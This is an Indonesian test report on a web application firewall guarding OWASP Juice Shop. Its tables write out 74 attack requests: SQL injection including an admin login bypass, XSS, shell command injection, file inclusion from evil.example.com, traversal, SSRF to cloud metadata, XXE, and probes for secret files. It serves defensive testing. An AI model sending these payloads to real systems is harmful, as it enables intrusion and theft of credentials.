# Hasil uji: Aerish WAF di depan OWASP Juice Shop

[OWASP Juice Shop](https://owasp.org/www-project-juice-shop/) adalah aplikasi web yang sengaja dibuat penuh celah untuk latihan
keamanan. Kami menaruh Aerish WAF di depannya, lalu mengirim serangan yang sama lewat dua jalur: langsung ke aplikasi dan
lewat WAF. Proyek ini tidak berafiliasi dengan OWASP.

Diuji 25 Desember 2026 lewat internet, tingkat **Standar**, mode **Blokir**, dengan Aerish WAF 0.1.0-rc.1, OWASP CRS 4.25.3,
dan Juice Shop 20.5.0.

## Hasil

| Koleksi | Serangan ditolak, tanpa WAF | Serangan ditolak, lewat WAF | Permintaan wajar diloloskan |
| --- | --- | --- | --- |
| [`effectiveness.sh`](../tests/waf/effectiveness.sh) | 0 dari 39 | **39 dari 39** | 16 dari 16 |
| [`run.sh`](../tests/waf/run.sh) | 0 dari 26 | **26 dari 26** | 17 dari 17 |
| [`semantic.sh`](../tests/waf/semantic.sh) | 0 dari 9 | **9 dari 9** | 6 dari 6 |
| **Jumlah** | **0 dari 74** | **74 dari 74** | **39 dari 39** |

Pengujian lewat WAF dijalankan dua kali, lewat HTTP dan HTTPS, dengan hasil yang sama. Sebagian serangan ada di lebih dari satu
koleksi, jadi permintaan yang benar-benar berbeda ada 45.

**0 dari 74 tanpa WAF bukan berarti 74 pembobolan.** Artinya serangannya sampai ke aplikasi. Sebanyak 69 di antaranya hanya
dijawab halaman depan, karena alamatnya memang tidak ada di Juice Shop.

## Serangan yang diarahkan ke fitur Juice Shop

| Serangan | Tanpa WAF | Lewat WAF |
| --- | --- | --- |
| Login admin tanpa sandi: `POST /rest/user/login` dengan email `' OR 1=1--` | **Bobol**, penyerang mendapat token admin | 403 |
| Injeksi SQL `UNION` di pencarian produk | 500, perintah sampai ke database tetapi data tidak keluar | 403 |
| XSS di API pencarian: `<iframe src="javascript:...">` | 200, diterima aplikasi, hasil kosong | 403 |
| Path traversal: `/ftp/../../../../etc/passwd` | 200, hanya halaman depan | 403 |

Login admin itu juga tercatat di papan skor Juice Shop sebagai tantangan yang terpecahkan.

## Batas pengujian ini

- Ini uji buatan kami sendiri dengan serangan yang umum, bukan jaminan. Celah di aplikasi tetap harus ditambal.
- XSS yang seluruhnya terjadi di browser, seperti alamat `#/search?q=...`, tidak melewati server, jadi tidak terlihat oleh WAF.
- Jalur tanpa WAF hanya diuji lewat HTTP.
- **Bug yang ditemukan:** di 0.1.0-rc.1, galat 500 dari aplikasi tercatat "Diblokir" di halaman Kejadian, padahal jawabannya
  tetap sampai ke pengunjung. Sejak 0.1.0-rc.2 galat seperti itu hanya tercatat sebagai terdeteksi (aturan 950100). Angka di atas
  dihitung dari status 403, jadi tidak berubah; putaran HTTPS sudah memakai mesin yang diperbaiki.

## Ulangi sendiri

Pasang Aerish WAF di depan aplikasi latihan, pilih mode **Blokir**, lalu jalankan dari folder utama. Uji hanya situs milik Anda sendiri.

```bash
tests/waf/effectiveness.sh --target http://ALAMAT-WAF --host situs.example.com
tests/waf/run.sh --target http://ALAMAT-WAF --host situs.example.com
tests/waf/semantic.sh --target http://ALAMAT-WAF --host situs.example.com
```

## Rincian 74 serangan

Kolom Aturan berisi aturan utama yang tercatat di log WAF. Permintaan ditulis dalam bentuk yang mudah dibaca; bentuk aslinya ada di skrip.

### SQL injection (17 pengujian)

**Cara kerjanya.** Penyerang menyisipkan potongan perintah SQL ke kolom atau alamat. Jika aplikasi menempelkannya langsung ke query, database ikut menjalankan perintah itu. **Kalau berhasil:** Masuk tanpa sandi, membaca seluruh isi tabel, atau menghapus data.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 1 | Menggabungkan hasil query dengan isi tabel users | `GET /products?id=1 UNION SELECT username,password FROM users` | 200 halaman depan | 403 | 942100 |
| 2 | Membuat syarat login selalu benar, sisanya dijadikan komentar | `GET /login?user=admin' OR 1=1-- -` | 200 halaman depan | 403 | 942100 |
| 3 | Membuat syarat pencarian selalu benar | `GET /item?id=1' OR '1'='1` | 200 halaman depan | 403 | 942100 |
| 4 | Menguji celah dari lamanya jawaban database | `GET /i?id=1' AND SLEEP(5)-- -` | 200 halaman depan | 403 | 942100 |
| 5 | UNION SELECT disamarkan dengan komentar dan huruf besar-kecil | `GET /p?id=1/**/uNiOn/**/sElEcT/**/1,2,3` | 200 halaman depan | 403 | 942100 |
| 6 | Menumpuk perintah kedua untuk menghapus tabel | `GET /q?id=1; DROP TABLE users;--` | 200 halaman depan | 403 | 942100 |
| 7 | Membuat syarat pencarian selalu benar | `POST /login`<br>`Content-Type: application/x-www-form-urlencoded`<br>`id=1' OR '1'='1` | 200 halaman depan | 403 | 942100 |
| 8 | Pola login tanpa sandi, dititipkan di kolom sandi | `POST /login`<br>`Content-Type: application/x-www-form-urlencoded`<br>`username=alice&password=' OR 1=1-- -` | 200 halaman depan | 403 | 10000040 |
| 9 | Membuat syarat login selalu benar, sisanya dijadikan komentar | `GET /login?user=admin' OR 1=1-- -` | 200 halaman depan | 403 | 942100 |
| 10 | Menggabungkan hasil query dengan isi tabel users | `GET /products?id=1 UNION SELECT username,password FROM users` | 200 halaman depan | 403 | 942100 |
| 11 | Menguji celah dari lamanya jawaban database | `GET /item?id=1 AND SLEEP(5)` | 200 halaman depan | 403 | 942100 |
| 12 | Menumpuk perintah kedua untuk menghapus tabel | `GET /q?id=1; DROP TABLE users;--` | 200 halaman depan | 403 | 942100 |
| 13 | Membuat syarat pencarian selalu benar | `GET /item?id=1' OR '1'='1` | 200 halaman depan | 403 | 942100 |
| 14 | Menggabungkan hasil query dengan isi tabel users | `GET /products?id=1 UNION SELECT username,password FROM users` | 200 halaman depan | 403 | 942100 |
| 15 | Membuat syarat login selalu benar, sisanya dijadikan komentar | `GET /login?user=admin' OR 1=1-- -` | 200 halaman depan | 403 | 942100 |
| 16 | UNION SELECT disamarkan dengan komentar dan huruf besar-kecil | `GET /p?id=1/**/uNiOn/**/sElEcT/**/1,2,3` | 200 halaman depan | 403 | 942100 |
| 17 | Membuat syarat pencarian selalu benar | `POST /login`<br>`Content-Type: application/x-www-form-urlencoded`<br>`id=1' OR '1'='1` | 200 halaman depan | 403 | 942100 |

### Cross-site scripting (XSS) (16 pengujian)

**Cara kerjanya.** Penyerang menitipkan kode JavaScript. Jika aplikasi menampilkannya kembali tanpa disaring, kode itu berjalan di browser pengunjung lain. **Kalau berhasil:** Sesi login pengunjung dicuri, atau halaman diubah atas nama korban.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 18 | Skrip dititipkan di kolom sandi | `POST /login`<br>`Content-Type: application/x-www-form-urlencoded`<br>`username=bob&password=p@ss;--<script>x</script>` | 200 halaman depan | 403 | 10000041 |
| 19 | Skrip pantulan yang membaca cookie | `GET /search?q=<script>alert(document.cookie)</script>` | 200 halaman depan | 403 | 941100 |
| 20 | Menutup atribut HTML, lalu membuka tag skrip | `GET /c?x="><script>alert(1)</script>` | 200 halaman depan | 403 | 941100 |
| 21 | Gambar rusak yang menjalankan skrip saat gagal dimuat | `GET /c?x=<img src=x onerror=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 22 | Gambar SVG yang menjalankan skrip saat dimuat | `GET /c?x=<svg/onload=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 23 | Atribut onload pada tag body | `GET /c?x="><body onload=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 24 | Skrip dititipkan di isi JSON sebuah komentar | `POST /api/comments`<br>`Content-Type: application/json`<br>`{"comment":"<script>alert(document.cookie)</script>"}` | 500 alamat tak dikenal | 403 | 941100 |
| 25 | Skrip pantulan yang membaca cookie | `GET /search?q=<script>alert(document.cookie)</script>` | 200 halaman depan | 403 | 941100 |
| 26 | Gambar rusak yang menjalankan skrip saat gagal dimuat | `GET /c?x=<img src=x onerror=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 27 | Gambar SVG yang menjalankan skrip saat dimuat | `GET /c?x=<svg/onload=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 28 | Atribut onload pada tag body | `GET /c?x="><body onload=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 29 | Tautan pengalihan yang isinya skrip | `GET /redir?u=javascript:alert(document.domain)` | 200 halaman depan | 403 | 941170 |
| 30 | Skrip pantulan sederhana | `GET /search?q=<script>alert(1)</script>` | 200 halaman depan | 403 | 941100 |
| 31 | Menutup atribut HTML, lalu membuka tag skrip | `GET /c?x="><script>alert(1)</script>` | 200 halaman depan | 403 | 941100 |
| 32 | Gambar rusak yang menjalankan skrip saat gagal dimuat | `GET /c?x=<img src=x onerror=alert(1)>` | 200 halaman depan | 403 | 941100 |
| 33 | Skrip dititipkan di isi JSON sebuah komentar | `POST /api/comments`<br>`Content-Type: application/json`<br>`{"comment":"<script>alert(document.cookie)</script>"}` | 500 alamat tak dikenal | 403 | 941100 |

### Injeksi perintah server (RCE) (8 pengujian)

**Cara kerjanya.** Penyerang menyambung perintah shell ke nilai yang diteruskan aplikasi ke sistem operasi, misalnya fitur ping. **Kalau berhasil:** Penyerang menjalankan perintah apa pun di server.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 34 | Perintah kedua disambung dengan titik koma | `GET /ping?host=127.0.0.1;cat /etc/passwd` | 200 halaman depan | 403 | 10000010 |
| 35 | Perintah dibungkus $( ) | `GET /run?cmd=$(cat /etc/passwd)` | 200 halaman depan | 403 | 10000010 |
| 36 | Perintah dibungkus tanda petik terbalik | <code>GET /run?cmd=&#96;id&#96;</code> | 200 halaman depan | 403 | 10000010 |
| 37 | Hasil perintah dialirkan ke shell | <code>GET /run?cmd=cat /etc/passwd &#124; sh</code> | 200 halaman depan | 403 | 10000010 |
| 38 | Perintah kedua disambung dengan titik koma | `GET /ping?host=127.0.0.1;cat /etc/passwd` | 200 halaman depan | 403 | 10000010 |
| 39 | Perintah dibungkus $( ) | `GET /run?cmd=$(cat /etc/passwd)` | 200 halaman depan | 403 | 10000010 |
| 40 | Perintah dibungkus tanda petik terbalik | <code>GET /run?cmd=&#96;id&#96;</code> | 200 halaman depan | 403 | 10000010 |
| 41 | Hasil perintah dialirkan ke shell | <code>GET /run?cmd=cat /etc/passwd &#124; sh</code> | 200 halaman depan | 403 | 10000010 |

### Baca berkas lokal (LFI) (4 pengujian)

**Cara kerjanya.** Parameter nama berkas diarahkan ke berkas lain di server, atau memakai pembungkus PHP untuk membaca kode sumber. **Kalau berhasil:** Konfigurasi, sandi, dan kode sumber terbaca.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 42 | Naik empat folder menuju /etc/passwd | `GET /download?file=../../../../etc/passwd` | 200 halaman depan | 403 | 930100 |
| 43 | Pembungkus PHP untuk membaca kode sumber | `GET /view?p=php://filter/convert.base64-encode/resource=index.php` | 200 halaman depan | 403 | 931130 |
| 44 | Naik empat folder menuju /etc/passwd | `GET /download?file=../../../../etc/passwd` | 200 halaman depan | 403 | 930100 |
| 45 | Pembungkus PHP untuk membaca kode sumber | `GET /view?p=php://filter/convert.base64-encode/resource=index.php` | 200 halaman depan | 403 | 931130 |

### Muat berkas dari luar (RFI) (2 pengujian)

**Cara kerjanya.** Parameter halaman diisi alamat server milik penyerang supaya aplikasi memuat dan menjalankan isinya. **Kalau berhasil:** Kode penyerang berjalan di server.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 46 | Memuat berkas dari server penyerang | `GET /load?page=http://evil.example.com/shell.txt` | 200 halaman depan | 403 | 931130 |
| 47 | Memuat berkas dari server penyerang | `GET /load?page=http://evil.example.com/shell.txt` | 200 halaman depan | 403 | 931130 |

### Path traversal dengan penyamaran (5 pengujian)

**Cara kerjanya.** Urutan ../ dipakai untuk keluar dari folder aplikasi. Bentuknya disamarkan dengan encoding supaya lolos dari penyaring sederhana. **Kalau berhasil:** Berkas di luar folder aplikasi terbaca.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 48 | Garis miring di-encode sekali | `GET /static?f=..%2f..%2f..%2fetc%2fpasswd` | 200 halaman depan | 403 | 930100 |
| 49 | Titik dan garis miring di-encode dua kali | `GET /static?f=..%252f..%252f..%252fetc%252fpasswd` | 200 halaman depan | 403 | 930100 |
| 50 | Titik ditulis dalam bentuk Unicode yang tidak sah | `GET /static?f=%c0%ae%c0%ae%2f%c0%ae%c0%ae%2fetc%2fpasswd` | 200 halaman depan | 403 | 930100 |
| 51 | Titik dan garis miring di-encode sekali | `GET /static?f=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` | 200 halaman depan | 403 | 930100 |
| 52 | Titik dan garis miring di-encode dua kali | `GET /static?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd` | 200 halaman depan | 403 | 930100 |

### Server dipaksa membuka alamat lain (SSRF) (2 pengujian)

**Cara kerjanya.** Fitur yang mengambil isi URL diarahkan ke alamat internal yang tidak terjangkau dari luar. **Kalau berhasil:** Kredensial cloud atau layanan internal bocor.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 53 | Alamat metadata cloud yang menyimpan kredensial server | `GET /fetch?url=http://169.254.169.254/latest/meta-data/` | 200 halaman depan | 403 | 934110 |
| 54 | Skema file:// untuk membaca berkas server | `GET /fetch?url=file:///etc/passwd` | 200 halaman depan | 403 | 930120 |

### Entitas XML dari luar (XXE) (2 pengujian)

**Cara kerjanya.** Dokumen XML memuat definisi entitas yang menunjuk ke berkas server. Pengurai XML yang longgar akan mengisinya. **Kalau berhasil:** Isi berkas server ikut terkirim ke penyerang.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 55 | Entitas XML dititipkan di parameter | `GET /parse?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` | 200 halaman depan | 403 | 941100 |
| 56 | Entitas XML dititipkan di isi JSON | `POST /api/import`<br>`Content-Type: application/json`<br>`{"doc":"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>"}` | 500 alamat tak dikenal | 403 | 941100 |

### Pemindai celah otomatis (6 pengujian)

**Cara kerjanya.** Alat pemindai dikenali dari User-Agent. Biasanya ini langkah pertama sebelum serangan sungguhan. **Kalau berhasil:** Penyerang mendapat peta celah situs.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 57 | Alat otomatis pencari SQL injection | `GET /`<br>`User-Agent: sqlmap/1.7-dev` | 200 halaman depan | 403 | 913100 |
| 58 | Pemindai kelemahan server web | `GET /`<br>`User-Agent: Mozilla/5.00 (Nikto/2.1.6)` | 200 halaman depan | 403 | 913100 |
| 59 | Pemindai celah berbasis pola | `GET /`<br>`User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)` | 200 halaman depan | 403 | 913100 |
| 60 | Alat otomatis pencari SQL injection | `GET /`<br>`User-Agent: sqlmap/1.7-dev` | 200 halaman depan | 403 | 913100 |
| 61 | Pemindai kelemahan server web | `GET /`<br>`User-Agent: Mozilla/5.00 (Nikto/2.1.6)` | 200 halaman depan | 403 | 913100 |
| 62 | Pemindai jaringan dan layanan | `GET /`<br>`User-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)` | 200 halaman depan | 403 | 913100 |

### Penyalahgunaan protokol HTTP (4 pengujian)

**Cara kerjanya.** Metode HTTP yang tidak wajar, atau baris baru yang diselipkan supaya jawaban server memuat header buatan penyerang. **Kalau berhasil:** Cookie palsu tertanam, atau header rahasia terpantul.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 63 | Metode TRACK dapat memantulkan header rahasia | `TRACK /` | 400 ditolak server | 403 | 911100 |
| 64 | Baris baru diselipkan untuk menanam cookie | `GET /redir?url=http://evil\r\nSet-Cookie: x=1` | 200 halaman depan | 403 | 921160 |
| 65 | Metode TRACK dapat memantulkan header rahasia | `TRACK /` | 400 ditolak server | 403 | 911100 |
| 66 | Baris baru diselipkan untuk menanam cookie | `GET /redir?url=http://evil\r\nSet-Cookie: x=1` | 200 halaman depan | 403 | 921160 |

### Pencarian berkas rahasia (8 pengujian)

**Cara kerjanya.** Penyerang menebak nama berkas yang sering tertinggal di server. **Kalau berhasil:** Sandi database, kunci cloud, atau kunci SSH bocor.

| No. | Serangan | Permintaan | Tanpa WAF | Lewat WAF | Aturan |
| --- | --- | --- | --- | --- | --- |
| 67 | Riwayat kode sumber | `GET /.git/config` | 200 halaman depan | 403 | 930130 |
| 68 | Konfigurasi berisi sandi dan kunci | `GET /.env` | 200 halaman depan | 403 | 930130 |
| 69 | Kunci akses AWS | `GET /.aws/credentials` | 200 halaman depan | 403 | 930130 |
| 70 | Cadangan konfigurasi WordPress | `GET /wp-config.php.bak` | 200 halaman depan | 403 | 920440 |
| 71 | Kunci SSH pribadi | `GET /.ssh/id_rsa` | 200 halaman depan | 403 | 930130 |
| 72 | Konfigurasi berisi sandi dan kunci | `GET /.env` | 200 halaman depan | 403 | 930130 |
| 73 | Riwayat kode sumber | `GET /.git/config` | 200 halaman depan | 403 | 930130 |
| 74 | Kunci akses AWS | `GET /.aws/credentials` | 200 halaman depan | 403 | 930130 |
